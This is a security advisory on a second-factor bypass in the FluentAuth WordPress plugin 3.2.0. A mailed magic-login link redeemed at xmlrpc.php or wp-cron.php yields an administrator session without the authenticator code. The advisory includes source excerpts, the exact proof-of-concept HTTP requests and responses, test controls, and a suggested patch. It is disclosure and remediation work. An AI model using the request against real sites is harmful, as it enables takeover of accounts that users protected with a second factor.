# FLUENTAUTH-2026-01: A magic login link redeemed at xmlrpc.php signs in without the authenticator-app code

- Product: FluentAuth - The Ultimate Authorization & Security Plugin for WordPress (https://wordpress.org/plugins/fluent-security/), 10,000 active installations
- Affected: 3.2.0, the latest release on wordpress.org when checked on 2026-12-03
- CVSS 3.1: 8.1 (High) `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (see Severity)
- CWE: CWE-288, Authentication Bypass Using an Alternate Path or Channel
- Reporter: thientc (VinSOC)
- Vendor status: reported to WPManageNinja (contact_support@wpmanageninja.com) on 2026-12-04 and accepted the same day. No fixed release as of 2026-12-17; 3.2.0 is still the latest version on wordpress.org.
- CVE: not assigned yet

## Summary

FluentAuth lets a user sign in with a link mailed to their address ("magic login"). When the account also has an authenticator app enrolled, the plugin's design is that the link proves the mailbox and the app code is still asked for. That holds when the link is opened on the front end or on `wp-login.php`.

It does not hold on `xmlrpc.php`. The link handler runs on `init` for every script that loads WordPress, and the two-factor step is skipped for any request where `XMLRPC_REQUEST` is defined. `POST /xmlrpc.php?fls_al=<link value>` with an empty body returns a `wordpress_logged_in_*` cookie for the account, with no code asked. On Apache with mod_php the same works at `wp-cron.php`.

Whoever holds the mailed link of an administrator with an authenticator app gets that administrator's session with the link alone. The second factor, which exists for the case where the mailbox is compromised, is not applied.

## Details

### The link is accepted on any script that loads WordPress

`MagicLoginHandler::register()` hooks `handleLinkRequest()` on `init` at priority 1 (`app/Hooks/Handlers/MagicLoginHandler.php:23-26`). The handler (`:474-490`):

```php
if (!isset($_GET['fls_al']) || !is_string($_GET['fls_al']) || !$this->isEnabled()) {
    return;
}

$hash = sanitize_text_field(wp_unslash($_GET['fls_al']));

if (is_user_logged_in()) {
    $this->makeLogin($hash);
    return;
}

if (isset($_SERVER['REQUEST_METHOD']) && $_SERVER['REQUEST_METHOD'] === 'POST') {
    if ($this->makeLogin($hash)) {
```

A logged-out GET renders a small page that posts the link back (`app/Views/magic_login/redeem.php:28-36`). That form carries no nonce and no extra field, so the redemption is a bare `POST <any path>?fls_al=<secret>:<id>`.

`makeLogin()` checks that the row is issued, the secret matches, the link has not expired (10 minutes) and claims the row with one UPDATE, so a link works once (`:575-636`). It then records what the link proves (`:641-650`):

```php
// The link came from their inbox, so the attempt limit must not block it.
Helper::setTokenVerifiedLogin(true);

/*
 * Redeeming the link is proof of the mailbox, so a second factor that proves the
 * same mailbox is not asked for again - it would be one factor twice. Anything
 * proving something else, an authenticator app or a passkey, still is: skipping
 * those would leave the mailbox as the only thing guarding an account that
 * explicitly asked for a stronger factor.
 */
Helper::setSatisfiedFactors([AuthFactor::EMAIL]);
```

and calls `wp_signon()` (`:664`, `:677`). So the intent is stated in the code: after a magic link, the authenticator app is still owed.

### The two-factor step exempts xmlrpc.php and cron by request type alone

The challenge is raised from `TwoFaHandler::maybe2FaRedirect()` (`app/Hooks/Handlers/TwoFaHandler.php:300-314`):

```php
/*
 * Nobody is waiting on this one - see isUnattendedRequest(). ...
 */
if ($this->isUnattendedRequest()) {
    return false;
}
```

and `isUnattendedRequest()` (`:1305-1316`) is:

```php
$unattended = (defined('XMLRPC_REQUEST') && XMLRPC_REQUEST)
    || (defined('WP_CLI') && WP_CLI)
    || wp_doing_cron();

return (bool)apply_filters('fluent_auth/unattended_login_request', $unattended);
```

The exemption is meant for XML-RPC clients that log in with a password and for sign-ins made from WP-CLI or cron, where there is no browser to show a form to. It looks only at the kind of request. It does not ask whether the sign-in in progress is a mailed-link redemption (`Helper::isTokenVerifiedLogin()`), which is always a person following a link.

`xmlrpc.php` defines `XMLRPC_REQUEST` before it loads WordPress, and `wp-cron.php` defines `DOING_CRON` the same way. Both then fire `init`, the link handler runs, `wp_signon()` runs, the two-factor step returns early, and the auth cookie is set on the response.

The plugin has a second check for requests that cannot show a challenge, `maybeDenyHeadlessLogin()` (`:664-758`). Its comment (`:647-655`) describes an earlier magic-link bypass through `admin-ajax.php` as "a complete bypass of the emailed code, the authenticator app and the under-attack challenge", and the check refuses that path now. It lets XML-RPC through for the same `isUnattendedRequest()` reason, and cron is not in its list.

### "Block XML-RPC requests" does not close it

The plugin's "Block XML-RPC requests" switch (`disable_xmlrpc`) filters `xmlrpc_enabled` (`app/Hooks/Handlers/BasicTasksHandler.php:142-149`). That turns off XML-RPC methods that need a login. `xmlrpc.php` still loads WordPress and fires `init`, so the redemption works with the setting on. I ran it both ways.

## Preconditions

1. FluentAuth > Settings: magic login enabled and two-factor with an authenticator app enabled for the victim's role. Both are off on a new install; they are the plugin's main login features.
2. The victim has enrolled an authenticator app.
3. The attacker holds a current, unused login link mailed to the victim. Anyone can make the site send one: the "Email me a login link" form on `wp-login.php` works for logged-out visitors and answers the same for every account. The mail goes only to the account address, so in practice the attacker reads the victim's mailbox, or gets the link some other way (a forwarded mail, a mail gateway log, a shared inbox). The link is valid for 10 minutes and works once.
4. `xmlrpc.php` is reachable. `wp-cron.php` works as well on mod_php; on PHP-FPM and LiteSpeed core finishes the response before WordPress loads, so the attacker would not receive the cookie there (read in source, not run).

Not needed: the victim's password, any WordPress account, any action by the victim.

## PoC

Test site: WordPress 7.1.5, PHP 8.3.37 (Apache, mod_php), FluentAuth 3.2.0. `marta.lindqvist` is an administrator with an authenticator app enrolled. She is the account in the recorded run; the table of other runs and the controls below were done with a second administrator test account set up the same way.

What the plugin does on the normal path. The link from the mail, posted back the way the plugin's own page does it:

```
POST /?fls_al=<secret>:<id>&force_redirect=yes HTTP/1.1
Host: <site>
Content-Length: 0
```

```
HTTP/1.1 302 Found
Location: /wp-login.php?fls_2fa=verify&login_hash=...&action=fls_2fa_verify
```

No `wordpress_logged_in_*` cookie is set. The page behind the redirect asks for the code: "Open your authenticator app and enter the current code for this site."

The same kind of link, a fresh one, sent to `xmlrpc.php`:

```
POST /xmlrpc.php?fls_al=<secret>:<id> HTTP/1.1
Host: <site>
Content-Length: 0
```

```
HTTP/1.1 302 Found
Set-Cookie: wordpress_logged_in_<hash>=marta.lindqvist%7C...; path=/; HttpOnly
Location: /xmlrpc.php
```

With that cookie:

```
GET /wp-admin/users.php HTTP/1.1
Host: <site>
Cookie: wordpress_logged_in_<hash>=<value>
```

returns 200 with the Users screen, and `GET /wp-json/wp/v2/users/me?context=edit` (with a REST nonce from `admin-ajax.php?action=rest-nonce`) returns the account with `"roles":["administrator"]`.

The link is requested with the "Email me a login link" form on `wp-login.php`, as described under Preconditions.

What I ran:

| Request | "Block XML-RPC requests" | Result |
|---|---|---|
| `POST /xmlrpc.php?fls_al=...`, empty body | off | 302, session cookie, administrator |
| `POST /xmlrpc.php?fls_al=...`, XML-RPC body (`system.listMethods`) | off | same |
| `POST /xmlrpc.php?fls_al=...`, empty body | on | same |
| `POST /xmlrpc.php?fls_al=...`, XML-RPC body | on | same |
| `POST /wp-cron.php?fls_al=...`, empty body | off | same (mod_php) |

Each run started with all of the account's sessions destroyed, a new link and no cookies. In the database no authenticator challenge row was written for the bypass runs and the account's authenticator row was unchanged.

Controls:

- A link that was already used, sent to `xmlrpc.php`: 200, "This sign-in link has expired or was already used.", no cookie.
- A valid link id with a wrong secret: the same page, no cookie, and the real link then still went to the code prompt on the normal path.
- A subscriber with no second factor: gets a session both ways, and `users.php` answers 403. The administrator access above comes from the victim's role, not from the endpoint.
- `admin-ajax.php?fls_al=...`: no cookie (the earlier fix). `/?rest_route=/...&fls_al=...`: redirect to the code prompt.

## Impact

An attacker who can read one mail of a FluentAuth user gets that user's session even though the user turned on an authenticator app. For an administrator this is full control of the site. Without this bug the same attacker stops at the code prompt.

I showed that the session opens `users.php` and `options-general.php` and is reported as administrator by the REST API. I did not change anything with it.

Not shown: any effect without the mailed link, or on a site with magic login or the authenticator factor off.

## Suggested fix

A mailed-link redemption is never an unattended request. One condition in `isUnattendedRequest()` is enough:

```diff
-        $unattended = (defined('XMLRPC_REQUEST') && XMLRPC_REQUEST)
+        $unattended = !Helper::isTokenVerifiedLogin() && (
+            (defined('XMLRPC_REQUEST') && XMLRPC_REQUEST)
             || (defined('WP_CLI') && WP_CLI)
-            || wp_doing_cron();
+            || wp_doing_cron()
+        );
```

With this change on a copy of 3.2.0 the three requests above (`xmlrpc.php` with and without a body, `wp-cron.php`) no longer set a session cookie; the authenticator challenge is issued as on the normal path. Still working afterwards: normal link redemption and password login for the administrator (both go to the code prompt), link login for a user without a second factor, and XML-RPC with an application password and with the account password. Putting the unpatched file back made the three requests work again.

It may be simpler to refuse `fls_al` outright when `XMLRPC_REQUEST` or `DOING_CRON` is defined, since no legitimate redemption arrives there. I did not test that variant.

Not run on the patched copy: users with the emailed-code factor, multisite, tokens issued through `fluent_auth/login_token_by_user_id`.

## Affected versions

Tested on 3.2.0 only. I did not check which release introduced the exemption.

## Severity

`AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`, 8.1.

- AC:H because the attacker needs the victim's mailed link, which is outside the attacker's control in the general case. The request itself is deterministic and worked in every run.
- PR:N and UI:N: no account is needed, and the victim does nothing. The attacker can trigger the mail.
- C/I/A:H are rated from the role of the session obtained (administrator). Only read access to two admin screens was exercised.

This is a bypass of the second factor for someone who already has the first. It is the mirror of the usual 2FA bypass that needs the password: here the first factor is the mailbox.

## Related advisories

Patchstack lists an "Email Verification Bypass" in FluentAuth <= 2.1.2, fixed in 3.0.0 (CVE-2026-78296). The public entry gives no detail. This finding is in 3.2.0, in code that handles the authenticator factor, and I do not believe it is the same issue. The earlier `admin-ajax.php` magic-link bypass mentioned in the plugin's own comments is fixed in 3.2.0 and is the closest relative.

## Timeline

- 2026-12-03 16:08 UTC: found in the 3.2.0 source.
- 2026-12-03 23:22 UTC: reproduced in the lab; fix tested.
- 2026-12-04: reported to the vendor (contact_support@wpmanageninja.com), accepted.
- 2026-12-17: no fixed release yet; advisory published.

## Credit

thientc (VinSOC)

All testing was done on a local WordPress install with test accounts and a local mail catcher. No live site was tested.
